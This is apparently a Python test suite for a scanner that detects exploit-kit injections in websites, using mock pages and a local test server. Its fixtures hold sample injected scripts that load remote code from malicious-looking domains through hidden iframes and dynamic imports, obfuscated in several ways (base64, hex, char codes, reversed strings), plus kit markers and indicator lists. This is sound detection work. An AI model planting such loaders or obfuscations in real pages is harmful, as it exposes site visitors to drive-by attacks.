"""Safe mock-ups of infected and clean pages. No test contacts the internet."""

import base64
import hashlib
import json
import tempfile
import threading
import time
import unittest
import urllib.error
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, HTTPServer

from darksword_site_checker import lookups
from darksword_site_checker.analyse import Page, check_code, check_page, lookalike, site_of
from darksword_site_checker.cli import defang
from darksword_site_checker.fetch import DESKTOP, IPHONE, BlockedHost, Fetcher, FetchError, Response
from darksword_site_checker.indicators import Indicator, Indicators, update
from darksword_site_checker.scan import scan

IND = Indicators.load(cache="/nonexistent")
SITE = "https://shop.example.com/"


class FakeFetch:
    """Serves fixed answers and records what was asked for."""

    def __init__(self, pages, desktop=None):
        self.pages, self.desktop, self.asked = pages, desktop or {}, []

    def __call__(self, url, agent=IPHONE, headers=None):
        self.asked.append(url)
        body = self.desktop.get(url, self.pages.get(url)) if agent == DESKTOP else self.pages.get(url)
        if body is None:
            raise urllib.error.HTTPError(url, 404, "missing", {}, None)
        kind = "text/javascript" if url.endswith(".js") else "text/html; charset=utf-8"
        return Response(url, body if isinstance(body, bytes) else body.encode(), kind)


def run(html, scripts=None, desktop=None, **options):
    fetch = FakeFetch({SITE: html, **(scripts or {})}, {SITE: desktop} if desktop else None)
    return scan(SITE, fetch, IND, delay=0, **options), fetch


class Infected(unittest.TestCase):
    def assertMatch(self, result, text):
        self.assertEqual(result.verdict, "match", result.findings)
        self.assertTrue(any(text in f.detail for f in result.findings if f.level == "match"), result.findings)

    def test_grazia_style_script_and_offscreen_frame(self):
        result, fetch = run('<script src="https://www.googlefonts.cc/pv.js"></script>'
                            '<iframe src="https://www.googlefonts.cc/x" width="0" height="0" style="position:absolute;left:-1000px"></iframe>')
        self.assertMatch(result, "googlefonts.cc")
        self.assertIn("hidden frame", {f.kind for f in result.findings})
        self.assertFalse([u for u in fetch.asked if "googlefonts" in u], "contacted an attacker host")

    def test_dynamic_import(self):
        self.assertMatch(run("<script>var a='x'; import('//lubodomdlya.com/assets/js/m.js')</script>")[0], "lubodomdlya.com")

    def test_code_prepended_to_the_sites_own_script(self):
        own = "https://shop.example.com/app.js"
        code = "var f=document.createElement('iframe');f.src='https://2tk1o2d6xrebzjo.icu/channel/x';/* app */"
        self.assertMatch(run('<script src="/app.js"></script>', {own: code})[0], "2tk1o2d6xrebzjo.icu")

    def test_known_file_by_hash(self):
        body = b"pretend kit file"
        digest = hashlib.sha256(body).hexdigest()
        IND.hashes[digest] = Indicator(digest, True, "test file", "")
        self.addCleanup(IND.hashes.pop, digest)
        self.assertMatch(run('<script src="https://cdn.example.net/a.js"></script>', {"https://cdn.example.net/a.js": body})[0], "identical")

    def test_simple_disguises(self):
        address = "https://lubodomdlya.com/m.js"
        disguised = {
            "base64": f"load(atob('{base64.b64encode(address.encode()).decode()}'))",
            "hex": "load('" + "".join(f"\\x{ord(c):02x}" for c in address) + "')",
            "joined": "load('https://lubod' + 'omdlya.com/m.js')",
            "char codes": f"load(String.fromCharCode({','.join(str(ord(c)) for c in address)}))",
            "percent": "load(unescape('https%3A%2F%2Flubodomdlya%2Ecom%2Fm.js'))",
            "reversed": f"load('{address[::-1]}'.split('').reverse().join(''))",
            "escaped slashes": "load('https:\\/\\/lubodomdlya.com\\/m.js')",
        }
        for name, code in disguised.items():
            with self.subTest(name):
                self.assertTrue(any("lubodomdlya.com" in f.detail for f in check_code(code, "x", IND, "example.com")))

    def test_kit_markers(self):
        for code in ('sessionStorage.setItem("_sw9","1")', "localStorage.hq_devid", "s.src='rce_loader.js'"):
            with self.subTest(code):
                self.assertEqual([f.kind for f in check_code(code, "x", IND, "example.com")], ["kit marker"])

    def test_second_page_is_read(self):
        result, _ = run('<a href="/stores">s</a>', {"https://shop.example.com/stores": '<script src="//lubodomdlya.com/m.js"></script>'})
        self.assertMatch(result, "lubodomdlya.com")


class Suspicious(unittest.TestCase):
    def test_unknown_domain_with_the_same_technique(self):
        # The published widgets.js loader, pointing at a domain that is on no list.
        code = ('const i=document.createElement("iframe");i.src="https://new-domain.example/a.html";i.style.width="1px";'
                'i.style.height="1px";i.style.position="absolute";i.style.left="-9999px";i.style.opacity="0.01";')
        result, _ = run(f"<script>{code}</script>")
        self.assertEqual((result.verdict, result.findings[0].kind), ("review", "hidden frame"))

    def test_only_iphones_get_the_script(self):
        script = "https://cdn.other.example/a.js"
        result, _ = run(f'<script src="{script}"></script>', {script: "1"}, desktop="<p>hi</p>")
        self.assertEqual([f.kind for f in result.findings], ["iPhone only"])

    def test_unestablished_host_is_not_called_a_match(self):
        name = next(v for v, i in IND.hosts.items() if not i.confirmed and v.endswith(".cc"))
        self.assertEqual(run(f'<script src="https://{name}/a.js"></script>')[0].verdict, "review")

    def test_lookalikes(self):
        for host in ("www.googlefonts.cc", "ajax.googleapls.com", "cdn.static-microsoft.com"):
            self.assertTrue(lookalike(host), host)
        for host in ("fonts.googleapis.com", "ajax.googleapis.com", "code.jquery.com", "example.com", "static.cloudflareinsights.com"):
            self.assertIsNone(lookalike(host), host)

    def test_new_domain(self):
        def fetch(url, agent=None):
            date = "2026-12-02T00:00:00Z" if "new.example" in url else "2010-01-01T00:00:00Z"
            return Response(url, json.dumps({"events": [{"eventAction": "registration", "eventDate": date}]}).encode(), "")
        found, _ = lookups.young_domains(fetch, ["a.new.example", "b.old.example"], now=datetime(2026, 12, 30, tzinfo=timezone.utc))
        self.assertEqual([f.detail for f in found], ["new.example was registered 28 days ago"])


class Speed(unittest.TestCase):
    def test_hostile_input_does_not_hang(self):
        for text in ("a" * 300_000, "a." * 150_000, "left:" * 50_000 + " " * 100_000, "<iframe " * 30_000, "'" * 200_000):
            start = time.monotonic()
            check_code(text, "x", IND, "example.com")
            self.assertLess(time.monotonic() - start, 5, text[:8])


class Clean(unittest.TestCase):
    def test_ordinary_page(self):
        result, _ = run('<link rel="stylesheet" href="https://fonts.googleapis.com/css?family=Inter">'
                        '<noscript><iframe src="https://www.googletagmanager.com/ns.html?id=GTM-1" height="0" width="0" '
                        'style="display:none;visibility:hidden"></iframe></noscript>'
                        '<iframe src="https://maps.vendor.example/embed" width="600" height="450" style="border:0"></iframe>'
                        "<script>var x = {width: 100, opacity: 1}</script>")
        self.assertEqual((result.verdict, result.findings), ("nothing-found", []))

    def test_article_about_the_attack(self):
        self.assertEqual(run("<p>The script came from googlefonts.cc and used rce_loader.js</p>")[0].verdict, "nothing-found")

    def test_unreadable_site_is_not_called_clean(self):
        result = scan("https://down.example/", FakeFetch({}), IND, delay=0)
        self.assertEqual(result.verdict, "not-checked")

    def test_unread_scripts_are_reported(self):
        result, _ = run('<script src="/gone.js"></script>')
        self.assertEqual(result.not_checked, [("https://shop.example.com/gone.js", "HTTP 404")])

    def test_robots_rules_apply_to_followed_links(self):
        result, fetch = run('<a href="/private/a">a</a>', {"https://shop.example.com/robots.txt": "User-agent: *\nDisallow: /private/",
                                                           "https://shop.example.com/private/a": "x"})
        self.assertNotIn("https://shop.example.com/private/a", fetch.asked)
        self.assertEqual(len(result.not_checked), 1)


class Lists(unittest.TestCase):
    def test_bundled_lists(self):
        self.assertGreater(len(IND.hosts), 400)
        self.assertGreater(len(IND.hashes), 250)
        self.assertTrue(IND.host("www.googlefonts.cc").confirmed)
        self.assertIsNone(IND.host("sdk.51.la"))
        self.assertIsNone(IND.host("nip.io"))
        self.assertIsNone(IND.host("notlubodomdlya.com"))
        self.assertIsNone(IND.host("s3.eu-south-1.amazonaws.com"))

    def test_bad_update_replaces_nothing(self):
        with tempfile.TemporaryDirectory() as folder:
            with self.assertRaises(ValueError):
                update(lambda url: Response(url, b"<html>error</html>\nx", ""), folder)
            self.assertGreater(len(Indicators.load(folder).hosts), 400)

    def test_site_of(self):
        self.assertEqual(site_of("www.shop.com.au"), "shop.com.au")
        self.assertEqual(site_of("a.b.example.com"), "example.com")

    def test_defang(self):
        self.assertEqual(defang("https://www.a-b.cc/x.js"), "hxxps://www.a-b[.]cc/x[.]js")

    def test_relative_and_base_addresses(self):
        page = Page('<base href="https://cdn.example.org/"><script src="a.js"></script>', SITE)
        self.assertEqual(page.scripts, ["https://cdn.example.org/a.js"])
        self.assertEqual(check_page(page, SITE, IND), [])


class Urlscan(unittest.TestCase):
    ROW = {"_id": "abc", "task": {"time": "2026-12-20T01:00:00Z"}, "page": {"domain": "shop.example.com"}}

    def answer(self, url, agent=None, headers=None):
        self.asked.append(url)
        return Response(url, json.dumps({"results": [self.ROW]}).encode(), "")

    def setUp(self):
        self.asked = []

    def test_history_covers_every_confirmed_domain(self):
        found = lookups.history(self.answer, "https://www.example.com/x", IND)
        self.assertEqual(len(found), 1)
        for name in IND.confirmed_domains():
            self.assertTrue(any(f"%22{name}%22" in u for u in self.asked), name)

    def test_hunt(self):
        self.assertEqual(lookups.hunt(self.answer, "lubodomdlya.com"),
                         ({"shop.example.com": ("2026-12-20", "https://urlscan.io/result/abc/")}, False))
        with self.assertRaises(FetchError):
            lookups.hunt(self.answer, 'x" OR domain:"y')


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/evil":
            self.send_response(302)
            self.send_header("Location", "https://lubodomdlya.com/")
            self.end_headers()
            return
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.end_headers()
        self.wfile.write(b"<p>caf\xc3\xa9</p>")

    def log_message(self, *args):
        pass


class Network(unittest.TestCase):
    def setUp(self):
        server = HTTPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        self.addCleanup(server.server_close)
        self.addCleanup(server.shutdown)
        self.base = f"http://127.0.0.1:{server.server_port}"

    def test_redirect_to_attacker_is_stopped_and_reported(self):
        fetch = Fetcher(IND, allow_private=True)
        with self.assertRaises(BlockedHost):
            fetch(self.base + "/evil")
        self.assertEqual(scan(self.base + "/evil", fetch, IND, delay=0).verdict, "match")

    def test_private_addresses_are_refused(self):
        with self.assertRaises(FetchError):
            Fetcher(IND)(self.base)
        self.assertIn("café", Fetcher(IND, allow_private=True)(self.base).text)


if __name__ == "__main__":
    unittest.main()
